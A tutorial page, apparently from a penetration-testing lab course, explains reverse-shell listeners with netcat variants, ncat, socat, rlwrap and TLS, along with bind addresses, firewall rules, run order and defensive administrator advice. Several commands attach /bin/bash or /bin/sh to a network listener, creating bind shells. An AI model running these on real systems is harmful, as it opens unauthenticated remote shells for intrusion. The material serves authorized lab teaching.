# Listeners: nc, ncat, socat, rlwrap and TLS

The listener is half of the reverse shell. It must exist before the payload, be bound to a reachable address, match the payload transport and stay alive. A listener that is not verified is a common source of “the payload did not work”.

> All examples are for isolated, authorized labs. No listener is opened by this site.

## The listener contract

A listener needs:

| Requirement | Question |
|---|---|
| Protocol | TCP or UDP? |
| Address family | IPv4, IPv6 or both? |
| Bind address | Loopback, a specific interface or all interfaces? |
| Port | Is it free, allowed and reachable? |
| Transport | Plain, TLS or a framework protocol? |
| Handler | Raw stream, shell, or framework session? |
| Lifetime | One connection or many? |
| Cleanup | Who stops it and removes the rule? |

## Netcat variants

### OpenBSD netcat

```bash
nc -lvn 4443
```

- `-l` listen.
- `-v` verbose.
- `-n` numeric addresses only (no DNS).
- `-p` may be required in some builds for the port.

OpenBSD `nc` usually has no `-e`. It can still be a listener for a payload that connects back and attaches its own descriptors. The listener just relays bytes.

### Traditional netcat

```bash
nc -lvnp 4443
```

The familiar `-e` option is available in some traditional builds:

```text
nc -lvnp 4444 -e /bin/bash
```

But `-e` is often removed or disabled. Do not design a lab around it without checking the exact binary.

### Ncat

```bash
ncat -lvnp 4443
ncat --ssl -lvnp 4443 --ssl-cert lab.crt --ssl-key lab.key
ncat -lvnp 4443 --sh-exec /bin/bash
```

Ncat adds TLS, connection brokering and access control. It is a different implementation from OpenBSD `nc`; flags and behavior differ.

### BusyBox nc

```bash
busybox nc -lp 4443 -e /bin/sh
```

Feature set depends on the BusyBox build. Test the exact binary in the lab.

## Socat

Socat is explicit and composable:

```bash
# plain listener, one connection
socat TCP-LISTEN:4443,reuseaddr -

# keep listening for multiple connections
socat TCP-LISTEN:4443,reuseaddr,fork -

# attach a PTY to a shell
socat TCP-LISTEN:4443,reuseaddr,fork EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
```

A TLS listener:

```bash
socat OPENSSL-LISTEN:4443,reuseaddr,fork,cert=lab.crt,key=lab.key,verify=0 -
```

`verify=0` encrypts but does not authenticate the peer. For a real deployment, use a certificate the payload can verify and a trust anchor it can check.

## rlwrap

`rlwrap` adds line editing, history and completion to a raw stream:

```bash
rlwrap -cAr nc -lvn 4443
```

It improves usability but does not allocate a PTY on the target. Full-screen programs and job control still need a PTY upgrade on the shell side.

## Framework handlers

A framework handler is more than a TCP listener. It speaks a payload protocol, manages sessions and may support staged payloads. The handler must match the payload exactly:

- platform and architecture;
- transport and port;
- staged or stageless;
- session type (shell or framework agent).

Starting a generic netcat listener for a framework payload may connect but not produce a usable session.

## Bind address

| Bind | Reachability |
|---|---|
| `127.0.0.1` | Local processes only |
| A specific interface address | Only that network |
| `0.0.0.0` | All IPv4 interfaces |
| `::` | All IPv6 interfaces (and often IPv4-mapped) |

A public relay should bind only the interface and port it intends to expose. `ss -ltnp` is the source of truth:

```bash
ss -ltnp | grep 4443
```

Output shows the address, port, process and whether the socket is actually listening.

## Firewall and NAT

The listener path must be open:

- inbound allow rule on the listener host;
- no NAT that hides the port;
- routing from the target network to the listener;
- egress allow rule on the target network;
- no proxy that requires a different protocol.

A listener on a public VPS may still be blocked by the provider’s firewall. A listener at home may need a port forward. A listener in a container may need a published port.

## Run order

1. Start the listener.
2. Verify the bind with `ss`.
3. Test reachability from the target network (with authorization).
4. Start the payload.
5. Confirm the callback.
6. Send a harmless command.
7. Upgrade the TTY if needed.
8. Record the session and the evidence.
9. Stop the listener and remove temporary rules.

Starting the payload first can leave a connection attempt in the target’s logs with no listener, and you may not get a second chance in a fragile lab.

## Logging

A listener should log:

- bind address and port;
- start and stop time;
- source address and port of each connection;
- bytes in/out;
- session duration;
- errors (bind failure, TLS failure, connection reset).

A public listener without logs is an unmanaged remote-access endpoint.

## Common failure modes

| Symptom | Cause |
|---|---|
| `bind: Address already in use` | Another process owns the port |
| Listener starts, target cannot connect | Bound to loopback or wrong interface |
| Connection arrives, no shell output | Payload descriptors or shell startup failed |
| Session dies immediately | stdin EOF, parent killed, shell invalid |
| TLS handshake fails | Payload is not TLS or certificate mismatch |
| Framework handler sees nothing | Payload transport or handler type mismatch |
| Intermittent resets | NAT timeout, proxy, MTU, rate limit |

## Home lab guidance

- Use a dedicated isolated network or VM network.
- Bind the listener to the lab interface, not the public internet.
- Use documentation addresses in notes and screenshots.
- Stop the listener and remove firewall exceptions after the exercise.
- Keep the lab separate from production credentials and browsers.

## Advanced administrator guidance

- Inventory public listeners and their owners.
- Require authentication and TLS for any listener that carries real data.
- Rate-limit and alert on new listening sockets.
- Log connection metadata at the host and network layers.
- Remove temporary listeners automatically where possible.
- Treat a forgotten listener as a security incident.

## Simulate it

- [Listeners — netcat, socat, rlwrap and the bind decision](#/sim/revshell-listener)
- [Troubleshooting a callback](#/sim/revshell-troubleshoot)

## References and further reading

- [OpenBSD nc manual](https://man.openbsd.org/nc)
- [Ncat — Nmap reference guide](https://nmap.org/book/ncat-man.html)
- [socat manual](https://www.dest-unreach.org/socat/doc/socat.html)
- [rlwrap](https://github.com/hanslub42/rlwrap)
- [OpenSSL s_server/s_client](https://docs.openssl.org/master/man1/openssl-s_client/)
- [RFC 9293 — TCP](https://www.rfc-editor.org/rfc/rfc9293)
- [MITRE ATT&CK — T1071 Application Layer Protocol](https://attack.mitre.org/techniques/T1071/)
- [MITRE ATT&CK — T1571 Non-Standard Port](https://attack.mitre.org/techniques/T1571/)

Next: [TTY upgrades, job control and terminal state](#/learn/revshell-04-tty-upgrades).
